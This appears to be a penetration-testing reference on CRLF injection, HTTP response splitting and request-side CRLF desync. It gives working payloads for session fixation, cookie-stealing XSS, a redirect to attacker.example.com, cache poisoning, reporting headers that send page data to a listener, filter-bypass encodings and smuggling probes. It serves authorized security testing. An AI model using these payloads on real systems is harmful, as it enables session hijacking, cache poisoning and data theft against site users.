# CRLF Injection & HTTP Response Splitting

## CRLF Injection

Objective: inject raw `\r\n` (`%0d%0a`) into any value the application echoes into a context where CRLF is a structural delimiter — HTTP headers, cookie values, log lines, redirect targets. HTTP Response Splitting (below) is the consequence for a downstream proxy/cache; test the other contexts independently.

**Session fixation via CRLF** — if a value reaches an outbound
`Set-Cookie` header unsanitized, inject a second header including a
CRLF-terminated cookie:
```
username=victim%0d%0aSet-Cookie:%20sessionid=ATTACKER_KNOWN_VALUE
```
If the app accepts the attacker-chosen session ID, get the victim to authenticate under it (e.g. via a crafted link) and then hijack the now-authenticated session using the value you planted.

**XSS via CRLF** — a blank line ends the header block early and the rest is your body, in the browser or in anything that re-parses the raw response. On a redirect the browser follows `Location` and never renders that body: it needs a non-redirect response, or the `Location` taken away (table below):
```
%0d%0a%0d%0a<script>alert(document.cookie)</script>
```
No cache is needed (unlike Response Splitting below).

**Open redirect via CRLF** — a *second* `Location` header injected after the real one does not redirect a browser: Chrome fails the load (`ERR_RESPONSE_HEADERS_MULTIPLE_LOCATION`) and Firefox refuses two different `Location` values as corrupted content. Test it only against a consumer that keeps one of the two (a server-side HTTP client, a proxy that de-duplicates; Safari: test), and record which it keeps:
```
Location: /safe-page%0d%0aLocation:%20https://attacker.example.com
```
In a browser, a header injected after `Location` earns its impact from the table below.

**Log injection** — CRLF into a value that reaches an application or access log forges log entries or breaks one-event-per-line parsers; low impact alone (note per the logging review checklist in `skill_ref('web-config', 'infra-proxy')`).

**Filter bypass**: raw `\r\n` is commonly blocked while alternate encodings survive — try double URL encoding (`%250d%250a`), Unicode variants (`%u000d%u000a`), and bare `\n`/`\r` alone (some parsers treat either on its own as a line terminator even when the literal CRLF pair is filtered; Firefox and Chromium end a header at a bare `%0a` over HTTP/1.1).

## One response header is control of the browser

**Assumption:** an injected response header matters only if it splits the response or changes `Location`. Browsers act on many others.

**Signal:** CR or LF reaching a response header: `return 302 https://host$uri`, a redirect parameter, a cookie or custom header built from input.

**Test** (own browser and listener, short lifetimes; behind a shared cache, the buster rule of `cache-poisoning.md`):

| Injected after `%0d%0a` | Effect |
|---|---|
| `Reporting-Endpoints: ep="https://<listener>"` and `Content-Security-Policy-Report-Only: script-src 'none' 'report-sample'; report-to ep` | reports the first 40 characters of each inline script and handler (policy `require-trusted-types-for 'script'; script-src 'report-sample' 'unsafe-inline'; report-to ep`: of each `innerHTML`/`eval` string) |
| `Connection-Allowlist-Report-Only: ();report-to=ep` | reports every URL the page requests |
| `Report-To` with `NEL` (`max_age` 60, `success_fraction` 1.0) | logs the origin's URLs for `max_age` |
| `Link: <data:text/css,...>; rel="StyleSheet"` | loads your CSS (Firefox 162; not Chrome 159) |
| `Clear-Site-Data: "cookies","storage"` (HTTPS, values quoted), then `Set-Cookie` in a second response | session fixation: to try in Safari |
| `No-Vary-Search: params` and `Cache-Control: max-age=60` | a cached reflected XSS answers other parameter values (Chrome 159, Firefox 162) |
| `Content-Encoding: br` or `deflate` | a compressed body passes HTML or JSON escaping |
| `CDN-Cache-Control: private="Location"` | a Cloudflare edge drops `Location`, so the redirect's injected body renders |

**Proof:** the header in one response and its effect in your browser, such as a report carrying your canary. Control: your own server sending it.

**Not it:** CR/LF stripped or only echoed in a body; a response no browser loads. No report over plain HTTP is no negative: the reporting rows need HTTPS on the page and on the listener.

**Siblings:** `charset=ISO-2022-JP` on an injected body slips past WAF signatures.

## HTTP Response Splitting (WSTG-INPV-15)

The CRLF case where the target is a downstream cache: the response is parsed as two, enabling cache poisoning or a client-side chain.

```
Header built from input:  Location: https://victim.com/main.jsp?interface=<INPUT>
Payload: advanced%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2035%0d%0a%0d%0a<html>Sorry,%20System%20Down</html>
```
A downstream cache that treats this as two distinct responses can be tricked into associating the *second* (attacker-controlled) response with a subsequent request for an arbitrary path (e.g. `/index.html`) — every later visitor hitting that cached path gets served attacker content, including an XSS payload if desired. `Location` and `Set-Cookie` are the most common injection headers. Practical caveats: cache-friendly headers (`Last-Modified` in the future) may be needed for the poisoned entry to actually get cached; CRLF may be filtered while alternate encodings aren't; some platforms only encode the path portion of a `Location` value while leaving the query string raw — target that gap specifically. Gray-box: GET-based payloads may get truncated by URL length limits — switch to POST for more room.

Broader cache-poisoning surface (unkeyed inputs, key normalization, parameter cloaking, fat GET): `cache-poisoning.md`.

## Request-side CRLF: one injected header is a desync

**Assumption:** smuggling needs two hops that read the client's framing headers differently. A CRLF in a value copied upstream writes a framing header after the frontend has framed the request.

**Signal:** input decoded or copied into the upstream request: nginx `proxy_pass http://backend$uri;` or `$document_uri`, a custom upstream header, a cookie value. Try it too when CL.TE/TE.CL probes are blocked.

**Test** (one header at a time; a `400` on stacked CRLFs does not rule out a single one):
```
GET /%20HTTP/1.1%0d%0aTransfer-Encoding:%20x%0d%0aX:%20x HTTP/1.1    → 501
GET /%20HTTP/1.1%0d%0aExpect:%20asdf%0d%0aX:%20x HTTP/1.1            → 417
GET /%20HTTP/13.37%0d%0aX:%20x HTTP/1.1                              → 505
```
Then framing, by timing: `POST /%20HTTP/1.1%0d%0aTransfer-Encoding:%20chunked%0d%0aX:%20x HTTP/1.1` with `Content-Length: 13` and body `d\r\nx=y\r\n0\r\n\r\n`. The frontend sends all 13 bytes; a chunk-reading backend waits for more.

**Proof:** the predicted status or stall, absent without the injected line. A second response or marker path is shown on a lab replica or by one gated request: a split on a reused upstream connection hands users each other's responses.

**Not it:** CRLF stripped or refused by the frontend; a response-side or log-only effect.

**Siblings:** request splitting with `Connection: keep-alive`; tunnelling with an injected `Expect: 100-continue` (nginx over-reads past the `100 Continue`; `HEAD` with `Range` sizes it); browser-powered, `fetch()` on the encoded URL. Gates (exploit steps are `state-change`; replay `cred-use`) and detection: `request-smuggling.md`, `http2-smuggling.md`.

## Next steps

- Injected `Set-Cookie` accepted as a session ID → `skill_ref('web-session', 'cookies-fixation')` for the fixation test and its remediation.
- Injected headers or a split response reach a shared cache → `references/cache-poisoning.md` (its buster, gate and cleanup rule applies).
- Injected `Location` overrides a redirect target → `skill_ref('web-client-side', 'redirect-navigation')` for open-redirect handling.
